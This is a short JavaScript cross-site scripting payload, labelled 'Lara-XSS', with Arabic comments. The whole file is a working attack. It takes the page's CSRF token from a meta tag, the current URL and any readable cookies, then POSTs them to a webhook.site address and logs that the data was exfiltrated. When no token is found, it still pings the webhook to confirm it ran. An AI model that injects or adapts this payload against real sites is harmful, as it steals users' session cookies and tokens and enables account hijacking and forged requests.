(function() {
    console.log("%c [!] Lara: Script Initiated", "color: #ff007f; font-weight: bold;");

    // 1. استخراج التوكن والبيانات الإضافية
    const csrfToken = document.querySelector('meta[name="csrf-token"]')?.content;
    const currentPage = window.location.href;
    const cookies = document.cookie; // اختيارية: اسحب الكوكيز إذا لم تكن HttpOnly

    if (csrfToken) {
        // 2. إرسال البيانات إلى Webhook
        fetch('https://webhook.site/797b8441-6a62-471c-9271-4b365d46053a', {
            method: 'POST',
            mode: 'no-cors', 
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                status: "Success",
                tag: "Lara-XSS",
                token: csrfToken,
                url: currentPage,
                cookies: cookies
            })
        }).then(() => {
            console.log('%c [+] Lara: Data exfiltrated successfully.', "color: #00ff00;");
        });
    } else {
        console.error('[-] Lara: CSRF Token not found.');
        // حتى لو لم يجد التوكن، أرسل إشعاراً بأن الكود اشتغل على الأقل
        fetch('https://webhook.site/797b8441-6a62-471c-9271-4b365d46053a?log=notoken');
    }
})();
